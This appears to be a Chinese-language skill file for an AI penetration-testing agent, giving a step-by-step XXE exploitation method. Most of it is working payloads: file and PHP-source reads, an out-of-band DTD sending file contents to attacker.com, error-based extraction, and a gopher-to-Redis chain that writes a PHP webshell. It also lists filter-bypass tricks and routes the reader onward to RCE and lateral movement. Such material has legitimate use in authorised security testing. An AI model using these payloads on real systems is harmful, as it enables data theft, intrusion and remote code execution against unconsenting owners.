---
name: xxe-xml-external-entity
description: |
  XXE（XML 外部实体注入）方法学与四模式决策树。覆盖 sink 定位（Content-Type: xml / SOAP / SVG 上传 / DOCX-XSLT /
  SSRF 侧 XML DOCTYPE）、解析器差异（libxml2 SAX vs DOM Xerces 默认解析行为）、四利用模式
  （基础 file:// 读取 / OOB DNS 回连 / Error-based 报错带数据 / SSRF 链打内网）、编码绕过（UTF-16/BOM/ENTITY 嵌套/参数实体）。
  触发场景：目标接受 XML 输入（REST/SOAP/API）、Content-Type: application/xml 或 text/xml、文件上传接受 SVG/DOCX/XLSX、
  PDF 渲染、SSRF 入口能用 XML DOCTYPE、想读本地文件（/etc/passwd/配置文件）、Blind XXE 用 OOB 拿数据、
  XXE 升级 SSRF 打内网 Redis、Java 栈 Xerces 默认开 XXE 时使用。
---

# SKILL: XML External Entity (XXE) — 四模式与解析器差异

你处理的是"目标解析 XML 时未禁外部实体，如何读取文件 / OOB 盲取 / 升级 SSRF 打内网"。

**核心原则**：先确认解析器是否解析外部实体（libxml2/Xerces/SAX/DOM 行为不同），再选四模式之一。

---

## 0. QUICK START 第一发

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```
- 回显 `/etc/passwd` 内容 → 基础 XXE 成立
- 回显报错含路径 → Error-based 可行
- 无回显无报错 → 转 OOB（DNS/HTTP 回连）或换解析器

---

## 1. sink 定位决策树

```
目标接受 XML 输入？
├─ Content-Type: application/xml / text/xml （REST API / SOAP）
│   └─ 直送 XML body
├─ 文件上传
│   ├─ SVG           → <svg> 里嵌 DOCTYPE
│   ├─ DOCX/XLSX/PPTX → Word/Excel 是 zip+XML，改 [Content_Types].xml/document.xml
│   ├─ XSL / XSLT    → stylesheet 本身是 XML
│   └─ RSS / Atom    → feed 解析器
├─ SSRF 入口能用 XML DOCTYPE（被 SSRF skill 提过）
├─ PDF 渲染（SVG 嵌 iframe）
├─ SAML 断言（见 saml skill）
└─ 非 XML → XXE 不适用，转其他漏洞类
```

## 2. 解析器差异（决定 payload 形态）

| 解析器/库 | 默认解析外部实体？ | 备注 |
|---|---|---|
| **PHP `libxml` < 2.9** | 是 | `libxml_disable_entity_loader(true)` 才禁 |
| PHP `libxml` ≥ 2.9 | 否（默认禁） | 多数现代 PHP 安全 |
| **Java Xerces / DOM/SAX** | **是（默认开）** | Java 栈 XXE 高发；需 `FEATURE_SECURE_PROCESSING` |
| Python `lxml` | 否（默认禁） | `resolve_entities=True` 才开 |
| Python `xml.etree.ElementTree` | 否 | 默认禁 |
| .NET `XmlDocument` | 是 | `XmlResolver=null` 才禁 |
| .NET `XmlReader` | 否（默认） | |
| Go `encoding/xml` | 否 | 实体不解析 |

> Java 栈默认开放 XXE，是 XXE 最高发场景。识别 Java 后优先测 XXE。

## 3. 四模式决策树

```
回显可行？
├─ 是 → 基础 file:// 读取
│       payload: <!ENTITY xxe SYSTEM "file:///etc/passwd">
│       局限：只能读文本文件，二进制会破坏 XML
│
├─ 报错带数据 → Error-based
│       payload: <!ENTITY xxe SYSTEM "file:///nonexistent/<%payload%>">
│       报错路径里带读到的内容（encoding 错误）
│       适用：报错回显但禁止回显内容
│
├─ 无回显但出网 → OOB (Blind XXE)
│       payload: 参数实体 + 外部 DTD
│       台阶：自建 HTTP/DNS 服务器收数据
│       适用：完全无回显
│
└─ 想打通内网 → SSRF 链
        payload: <!ENTITY xxe SYSTEM "http://内网:port/">
        或 gopher:// 打 Redis（见 chain-to-ssrf-rce.md）
```

### 3.1 基础读取
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>

# 读 PHP 源码用 php:// wrapper（PHP 栈）
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">

# Windows
<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
```

### 3.2 OOB Blind（无回显）
两步：外部 DTD + 参数实体。需自建服务器。

**attacker.com/evil.dtd**:
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?d=%file;'>">
%eval;
%exfil;
```

**请求 payload**:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd"> %xxe;]>
<foo>test</foo>
```
流程：目标拉 evil.dtd → `%file` 读文件 → `%eval` 构造外带 entity → `%exfil` 触发 `http://attacker.com/?d=<内容>`。

**纯 DNS OOB**（HTTP 出不去时）：
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://\\%file;.attacker.com/'>">
```

### 3.3 Error-based
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd SYSTEM "http://attacker.com/error.dtd">
  %dtd;
]>
<foo>test</foo>
```
error.dtd 让解析器在报错路径里吐 file 内容（encoding mismatch）。

### 3.4 SSRF 链
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:8080/">]>
<foo>&xxe;</foo>

# gopher 打 Redis（同 SSRF skill 的 gopher 玩法）
<!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/_FLUSHALL%0aCONFIG%20SET%20dir%20/var/www/html%0aCONFIG%20SET%20dbfilename%20shell.php%0aSET%20x%20'%3C?php%20system($_GET['c']);?%3E'%0aSAVE%0a">
```
完整 XXE→SSRF→Redis→RCE 链见 [references/chain-to-ssrf-rce.md](references/chain-to-ssrf-rce.md)。

---

## 4. 编码/绕过速查

| 过滤 | 绕过 |
|---|---|
| `<!DOCTYPE` 拦 | UTF-16 BOM `\xFF\xFE` 头让 WAF 误判文本 |
| 关键字黑名单 | ENTITY 实体名混淆（不影响语义） |
| `SYSTEM` 拦 | `PUBLIC` 公共实体替代 |
| 只读 XML 不解析实体 | 改 CDATA 包裹 `<![CDATA[&xxe;]]>` |
| XML 校验严格 | 用 SVG/DOCX 这种"包装 XML"上传绕过 |
| 大小写敏感 | XML 关键字本就大小写不敏感 |

参数实体（`%` 实体）只能在 DTD 里用，普通实体（`&` 实体）在文档体内用。OOB 必须用参数实体。

---

## 5. 升级路径

```
基础 XXE 成立？
├─ 读文件 → Level 3：取配置/凭据/*.env/源码（php://filter base64 读 PHP 源码）
├─ OOB 取数据 → Level 3：盲取任意文件
├─ SSRF 打内网服务（Redis/Elasticsearch/Docker API/actuator）
│   → 回到 ssrf skill，按内网服务直击表打
│   → Redis gopher → RCE（Level 1）
└─ 读取敏感配置后凭据横向 → intranet-pentest
```

---

## 必须避免的坑

1. **别拿 Java payload 打 Python** — Python `lxml`/`ElementTree` 默认禁实体，Java Xerces 默认开。看清栈。
2. **OOB 要自建服务器** — Burp Collaborator / 自建 VPS 的 HTTP+DNS。本地靶机不出网就别用 OOB。
3. **参数实体 vs 普通实体别混** — `%ent;` 在 DTD 内、`&ent;` 在文档内。OOB 顺序错了会报"未声明实体"。
4. **二进制文件读不出** — `file://` 读二进制会破坏 XML 编码，用 `php://filter/convert.base64-encode/`（PHP）或 UTF-16 编码 entity。
5. **SVG 上传 XXE 是高频盲点** — 很多应用只校验扩展名/MIME，SVG 内 DOCTYPE 直接受解析。
6. **DOCX XXE 要改 zip 内 XML** — 解压 docx → 改 `word/document.xml` 加 DOCTYPE → 重新 zip → 上传。
7. **PHP `libxml` ≥ 2.9 默认禁** — 看到 PHP 不要第一发就上 XXE，先验 `libxml` 版本或直接试。

## Reference 文件使用指南

| 场景 | 读取文件 | 触发条件 |
|---|---|---|
| 四类 payload 完整模板（基础/OOB/Error/参数实体）+ 各语言解析器开关 | `references/payload-recipes.md` | 要构造具体 payload；需要知道某语言怎么开/关外部实体 |
| XXE→SSRF→Redis gopher→RCE 全链 | `references/chain-to-ssrf-rce.md` | 基础 XXE 成立、想升级 RCE；回指 SSRF skill |
| 本地 PAT 语料 XXE 完整集 | `../payloads-all-the-things/references/XXE Injection/README.md` | 需要更多变体/工具（XXEExploit/xxeinjector）用法 |

## 与其他 skill 的关系

- SSRF（XXE 是 SSRF 的一个入口）→ `ssrf-server-side-request-forgery`，其 `references/url-scheme-attacks.md` 含 gopher Redis
- SAML 断言 XXE → `saml-sso-assertion-attacks`
- 文件上传达 RCE → `file-upload-to-rce`
- 拿 RCE 后 → `remote-cmd-execution`
- 全方法学路由 → `pentest-playbook`
